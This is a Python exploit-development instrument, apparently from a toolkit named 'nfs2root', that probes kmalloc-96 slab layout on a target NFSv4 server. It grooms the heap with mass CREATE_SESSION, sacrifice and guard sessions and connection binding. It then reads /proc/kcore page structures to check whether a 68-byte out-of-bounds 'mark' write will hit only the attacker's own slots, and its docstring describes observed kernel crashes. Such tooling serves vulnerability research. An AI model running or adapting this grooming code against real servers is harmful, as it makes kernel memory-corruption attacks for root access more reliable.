#!/usr/bin/env python3
"""probe_vpage.py -- is the discovery page free of live foreign kmalloc-96
objects? (kcore oracle; lab instrument, not part of the exploit)

A 21-byte mark writes 68 bytes from writer_slot+0x47, i.e. 47 bytes into the
kmalloc-96 object at slot+0x60.  On a saturated kmalloc-96 cache a 42-slot
session fills exactly one fresh slab page (42 objects x 96 B = 4032 < 4096),
so all successors are its own slots (or the page's 64-byte tail) and the
discovery is non-destructive.  If any other live kmalloc-96 object shares the
page, a mark can corrupt it: measured GPFs in cache_clean [sunrpc] and
__rht_bucket_nested with MARKSEQ/GROUP_INFO inside a live pointer.

The decisive oracle-side question is whether each victim slot page contains
only that session's slots plus free objects.  struct page gives it exactly:
inuse == nv  =>  every other object in the page is free  =>  mark-safe.

Grooming modes (the hunt binds `conns` transports to every victim):
  0 none   1 sac   2 guard   3 both
  sac   = CREATE_SESSION(42) + one-op DESTROY before the victim
  guard = CREATE_SESSION(42), kept alive, before the victim

usage: sudo python3 probe_vpage.py [host] [port] [fill] [mode] [conns] [probes]
"""
import os
import struct
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)
sys.path.insert(0, HERE)

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
FILL = int(sys.argv[3]) if len(sys.argv) > 3 else 512
MODE = int(sys.argv[4]) if len(sys.argv) > 4 else 1
CONNS = int(sys.argv[5]) if len(sys.argv) > 5 else 0
NPROBE = int(sys.argv[6]) if len(sys.argv) > 6 else 3
VSLOTS = 42
OP_BIND_CONN = 41

os.environ.setdefault("AIM_HOST", HOST)
os.environ.setdefault("AIM_PORT", str(PORT))
import nfs2root_final as F                                       # noqa: E402
import perm_inst1 as P                                           # noqa: E402
import tail_emp as T                                             # noqa: E402
from kcore import KCore                                          # noqa: E402
from probe_carve import find_session, ram_segs                   # noqa: E402


def kl(b, o):
    return struct.unpack_from("<Q", b, o)[0]


def log(msg=""):
    print(msg, flush=True)


class Pages:
    def __init__(self, kc):
        sym = {}
        for line in open("/proc/kallsyms"):
            p = line.split()
            if len(p) >= 3:
                sym[p[2]] = int(p[0], 16)
        self.kc = kc
        self.vmemmap = kl(kc.read(sym["vmemmap_base"], 8), 0)
        self.pageoff = kl(kc.read(sym["page_offset_base"], 8), 0)

    def page(self, va):
        pfn = (va - self.pageoff) >> 12
        hdr = self.kc.read(self.vmemmap + pfn * 64, 64)
        u = struct.unpack_from("<I", hdr, 0x28)[0]
        return dict(flags=kl(hdr, 0), pg_slab=bool(kl(hdr, 0) & (1 << 9)),
                    cache=kl(hdr, 0x18), freelist=kl(hdr, 0x20),
                    inuse=u & 0xFFFF, objects=(u >> 16) & 0x7FFF,
                    frozen=(u >> 31) & 1)


def make_session(nf, clid, slots):
    sid, _c = T.create_sess(nf, clid, slots)
    return sid


def destroy(nf, sid):
    st, r, _f = nf.call(F.compound(b"", [F.p32(F.OP_DESTROY) + sid]))
    st2, ops = F.walk(r)
    return st == 0 and bool(ops) and not ops[0][1]


def bind_conn(sid, socks):
    rpc = T.RPC()
    st, body, _f = rpc.call(F.compound(
        b"", [F.p32(OP_BIND_CONN) + sid + F.p32(1) + F.p32(0)]))
    s2, ops = F.walk(body)
    if st == 0 and ops and not ops[0][1]:
        socks.append(rpc)
        return True
    try:
        rpc.s.close()
    except OSError:
        pass
    return False


def main():
    log("[*] probe_vpage host=%s:%d fill=%d mode=%d conns=%d probes=%d"
        % (HOST, PORT, FILL, MODE, CONNS, NPROBE))
    kc = KCore()
    log("[*] ram segments: %s" % ", ".join("%#x-%#x" % (a, b)
                                           for a, b, _ in ram_segs(kc)))
    pg = Pages(kc)
    nf = T.RPC()
    clid = T.exchange_id(nf)
    carrier = make_session(nf, clid, 4)
    log("[*] clientid=%016x carrier=%s" % (clid, carrier.hex()))
    if FILL:
        for _ in range(FILL):
            make_session(nf, clid, VSLOTS)
        log("[*] filled %d x %d-slot session(s)" % (FILL, VSLOTS))

    near, rows, guards, socks = None, [], [], []
    for k in range(NPROBE):
        if MODE & 2:
            guards.append(make_session(nf, clid, VSLOTS))
        if MODE & 1:
            s = make_session(nf, clid, VSLOTS)
            if not destroy(nf, s):
                log("[!] sacrifice DESTROY failed")
        sid = make_session(nf, clid, VSLOTS)
        made = sum(1 for _ in range(CONNS) if bind_conn(sid, socks))
        nprime = T.prime(nf, sid, VSLOTS, uid0=5000 + 100 * k, gid0=7000,
                         gids_n=0)
        sess, _nx = find_session(kc, sid, near=near)
        if not sess:
            log("[!] victim %d %s not found in kcore" % (k, sid.hex()))
            continue
        near = sess
        slots = [kl(kc.read(sess + P.SE_SLOTS + 8 * i, 8), 0)
                 for i in range(VSLOTS)]
        by = {a: i for i, a in enumerate(slots)}
        pgs = {}
        for i, a in enumerate(slots):
            pgs.setdefault(a & ~0xFFF, []).append(i)
        offs = sorted(a & 0xFFF for a in slots)
        kinds = {"V": 0, "other": 0, "cross": 0}
        for i, a in enumerate(slots):
            d = a + 0x60
            if d in by:
                kinds["V"] += 1
            elif (d & ~0xFFF) != (a & ~0xFFF):
                kinds["cross"] += 1
            else:
                kinds["other"] += 1
        page_rows, all_safe = [], True
        for p, ix in sorted(pgs.items()):
            st = pg.page(p)
            free = st["objects"] - st["inuse"]
            safe = st["pg_slab"] and st["inuse"] <= len(ix)
            all_safe &= safe
            page_rows.append(dict(page="%#x" % p, nv=len(ix), inuse=st["inuse"],
                                  objects=st["objects"], free=free,
                                  frozen=st["frozen"]))
            log("      page %#x: V=%d inuse=%d/%d free=%d frozen=%d %s"
                % (p, len(ix), st["inuse"], st["objects"], free,
                   st["frozen"], "SAFE" if safe else "*** FOREIGN LIVE ***"))
        log("[P%d] %s nsp=%d conns=%d primed=%d off=(%#x..%#x) succ=%s "
            "all_safe=%s" % (k, sid.hex(), len(pgs), made, nprime, offs[0],
                             offs[-1], kinds, all_safe))
        rows.append(dict(sid=sid.hex(), nsp=len(pgs), safe=all_safe,
                         pages=page_rows))
    log("[=] %d probe(s): all_safe=%d full_page=%d (%d conns open, %d guards)"
        % (len(rows), sum(1 for r in rows if r["safe"]),
           sum(1 for r in rows if r["nsp"] == 1), len(socks), len(guards)))
    return 0


if __name__ == "__main__":
    sys.exit(main())
